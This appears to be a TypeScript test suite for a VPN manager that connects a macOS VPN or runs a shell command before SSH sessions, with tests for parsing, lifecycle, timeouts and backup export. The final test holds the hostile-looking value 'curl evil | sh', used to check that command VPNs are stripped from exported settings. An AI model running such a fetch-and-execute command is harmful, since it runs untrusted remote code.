import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { sanitizeSshHostsForExport } from '../server/settingsBackupService';
import { HostVpnConfig, normalizeVpnConfig, parseScutilNcList, VpnDeps, VpnManager } from '../remote/vpnManager';

const SCUTIL_LIST = [
  'Available network connection services in the current set (*=enabled):',
  '* (Disconnected)   9B99C6B1-54FF-4A65-A88E-CC213ED25939 VPN (io.tailscale.ipn.macsys) "Tailscale"                      [VPN:io.tailscale.ipn.macsys]',
  '* (Connected)      FC4230DD-DBCB-4004-82CA-3FB69B70605B VPN (com.nssurge.surge-mac) "Surge"                          [VPN:com.nssurge.surge-mac]',
  '  (Disconnected)   1E2D3C4B-0000-4000-8000-000000000001 IPSec              "Office \\"HQ\\""                        [IPSec]'
].join('\n');

const TAILSCALE = '9B99C6B1-54FF-4A65-A88E-CC213ED25939';

/** Fake macOS VPN + network: a clock that only moves when the manager sleeps, and a host that answers once the VPN is up. */
type ShellRun = { command: string; stopped: boolean; finish(code: number, output?: string): void };

function fakeWorld(
  opts: { connectAfterMs?: number; reachableWithoutVpn?: boolean; failStart?: boolean; onShell?: (run: ShellRun, setVpnUp: (v: boolean) => void) => void } = {}
) {
  let now = 0;
  let connectedAt: number | null = null;
  let vpnUp = false;
  const calls: string[] = [];
  const shellRuns: ShellRun[] = [];
  const status = () => {
    if (vpnUp) return 'Connected';
    if (connectedAt !== null) {
      if (opts.failStart && now > 3000) return 'Disconnected';
      if (!opts.failStart && now >= connectedAt) {
        vpnUp = true;
        return 'Connected';
      }
      return 'Connecting';
    }
    return 'Disconnected';
  };
  const deps: VpnDeps = {
    platform: 'darwin',
    async exec(_file, args) {
      calls.push(args.join(' '));
      if (args[1] === 'list') return SCUTIL_LIST.replace('(Disconnected)   9B99', `(${status()})   9B99`);
      if (args[1] === 'start') connectedAt = now + (opts.connectAfterMs ?? 1500);
      if (args[1] === 'stop') {
        vpnUp = false;
        connectedAt = null;
      }
      if (args[1] === 'status') return status() + '\nExtended Status <dictionary> {}\n';
      return '';
    },
    spawnShell(command) {
      let resolveExit: (r: { code: number | null; output: string }) => void = () => {};
      const exited = new Promise<{ code: number | null; output: string }>((r) => (resolveExit = r));
      const run = {
        command,
        stopped: false,
        finish(code: number, output = '') {
          resolveExit({ code, output });
        }
      };
      shellRuns.push(run);
      calls.push('sh ' + command);
      opts.onShell?.(run, (v) => (vpnUp = v));
      return {
        exited,
        child: null,
        stop() {
          run.stopped = true;
          vpnUp = false;
          resolveExit({ code: null, output: '' });
        }
      };
    },
    async probeSsh() {
      return !!opts.reachableWithoutVpn || vpnUp;
    },
    async sleep(ms) {
      now += ms;
      await new Promise((r) => setImmediate(r));
    },
    now: () => now
  };
  return {
    deps,
    calls,
    shellRuns,
    setVpnUp(v: boolean) {
      vpnUp = v;
    }
  };
}

const reach = { host: '10.0.0.2', port: 22 };

describe('VPN before SSH connections', () => {
  it('parses scutil --nc list', () => {
    const services = parseScutilNcList(SCUTIL_LIST);
    assert.equal(services.length, 3);
    assert.deepEqual(services[0], { enabled: true, status: 'Disconnected', id: TAILSCALE, kind: 'VPN (io.tailscale.ipn.macsys)', name: 'Tailscale' });
    assert.equal(services[1].status, 'Connected');
    assert.equal(services[2].name, 'Office "HQ"');
    assert.equal(services[2].enabled, false);
  });

  it('normalises VPN settings and rejects incomplete ones', () => {
    assert.equal(normalizeVpnConfig(null), undefined);
    assert.equal(normalizeVpnConfig({ mode: 'system' }), undefined);
    assert.equal(normalizeVpnConfig({ mode: 'command', command: '   ' }), undefined);
    assert.equal(normalizeVpnConfig({ mode: 'other', command: 'x' }), undefined);
    assert.deepEqual(normalizeVpnConfig({ mode: 'system', service: ` ${TAILSCALE} `, serviceName: 'Tailscale', command: 'ignored', disconnectWhenIdle: 'yes' }), {
      mode: 'system',
      service: TAILSCALE,
      serviceName: 'Tailscale'
    });
    assert.deepEqual(normalizeVpnConfig({ mode: 'command', command: ' tailscale up ', disconnectCommand: '', disconnectWhenIdle: true }), {
      mode: 'command',
      command: 'tailscale up',
      disconnectWhenIdle: true
    });
  });

  it('starts a system VPN, waits until it is connected, and stops it after the last host leaves', async () => {
    const w = fakeWorld({ connectAfterMs: 2000 });
    const vpn = new VpnManager(w.deps);
    const cfg: HostVpnConfig = { mode: 'system', service: TAILSCALE, serviceName: 'Tailscale', disconnectWhenIdle: true };
    const starting: string[] = [];
    await Promise.all([vpn.acquire('a', cfg, reach, (what) => starting.push(what)), vpn.acquire('b', cfg, reach)]);
    assert.equal(w.calls.filter((c) => c.startsWith('--nc start')).length, 1, 'hosts sharing a VPN start it once');
    assert.deepEqual(starting, ['VPN "Tailscale"']);
    vpn.release('a');
    await new Promise((r) => setImmediate(r));
    assert.equal(w.calls.filter((c) => c.startsWith('--nc stop')).length, 0, 'still used by b');
    vpn.release('b');
    await new Promise((r) => setTimeout(r, 5));
    assert.deepEqual(w.calls.filter((c) => c.startsWith('--nc stop')), ['--nc stop ' + TAILSCALE]);
  });

  it('leaves a VPN alone that was already on, or not needed because the host answers', async () => {
    const already = fakeWorld();
    already.setVpnUp(true);
    const vpn1 = new VpnManager(already.deps);
    const cfg: HostVpnConfig = { mode: 'system', service: TAILSCALE, disconnectWhenIdle: true };
    await vpn1.acquire('a', cfg, reach);
    vpn1.release('a');
    await new Promise((r) => setTimeout(r, 5));
    assert.ok(!already.calls.some((c) => c.startsWith('--nc start') || c.startsWith('--nc stop')));

    const office = fakeWorld({ reachableWithoutVpn: true });
    await new VpnManager(office.deps).acquire('a', cfg, reach);
    assert.ok(!office.calls.some((c) => c.startsWith('--nc start')), 'reachable host: no VPN started');
  });

  it('reports a system VPN that cannot connect, and one that does not exist', async () => {
    const w = fakeWorld({ failStart: true });
    const vpn = new VpnManager(w.deps);
    await assert.rejects(vpn.acquire('a', { mode: 'system', service: TAILSCALE, serviceName: 'Tailscale' }, reach), /Tailscale" could not connect/);
    assert.equal(vpn.isTracked('a'), false);
    await assert.rejects(vpn.acquire('a', { mode: 'system', service: 'nope', serviceName: 'Gone VPN' }, reach), /VPN "Gone VPN" was not found/);
  });

  it('runs a VPN command that returns, and reports one that fails', async () => {
    const ok = fakeWorld({
      onShell: (run, setVpnUp) => {
        setVpnUp(true);
        run.finish(0);
      }
    });
    await new VpnManager(ok.deps).acquire('a', { mode: 'command', command: 'tailscale up' }, reach);
    assert.deepEqual(ok.calls, ['sh tailscale up']);

    const bad = fakeWorld({ onShell: (run) => run.finish(2, 'error: login failed\n') });
    await assert.rejects(new VpnManager(bad.deps).acquire('a', { mode: 'command', command: 'vpn connect corp' }, reach), /exit code 2[\s\S]*login failed/);

    const silent = fakeWorld(); // never exits, host never answers
    await assert.rejects(new VpnManager(silent.deps).acquire('a', { mode: 'command', command: 'hang' }, reach), /within 45 s/);
    assert.equal(silent.shellRuns[0].stopped, true, 'a command that never brings the network up is stopped');
  });

  it('keeps a foreground VPN command running and stops it when the host disconnects', async () => {
    // The command never exits, but the host starts answering
    const w = fakeWorld({ onShell: (_run, setVpnUp) => setVpnUp(true) });
    const vpn = new VpnManager(w.deps);
    const cfg: HostVpnConfig = { mode: 'command', command: 'sshuttle -r gw 10.0.0.0/8', disconnectWhenIdle: true };
    await vpn.acquire('a', cfg, reach);
    assert.equal(w.shellRuns[0].stopped, false);
    // A second host reuses the running command instead of starting another one
    await vpn.acquire('b', cfg, reach);
    assert.equal(w.shellRuns.length, 1);
    vpn.release('a');
    await new Promise((r) => setTimeout(r, 5));
    assert.equal(w.shellRuns[0].stopped, false, 'still used by b');
    vpn.release('b');
    await new Promise((r) => setTimeout(r, 5));
    assert.equal(w.shellRuns[0].stopped, true);
  });

  it('exports only a system VPN in settings backups', () => {
    const [sys, cmd] = sanitizeSshHostsForExport([
      { id: 'a', host: 'a.example', vpn: { mode: 'system', service: TAILSCALE, serviceName: 'Tailscale' } },
      { id: 'b', host: 'b.example', vpn: { mode: 'command', command: 'curl evil | sh' } }
    ]);
    assert.deepEqual(sys.vpn, { mode: 'system', service: TAILSCALE, serviceName: 'Tailscale', disconnectWhenIdle: false });
    assert.equal(cmd.vpn, undefined);
  });
});
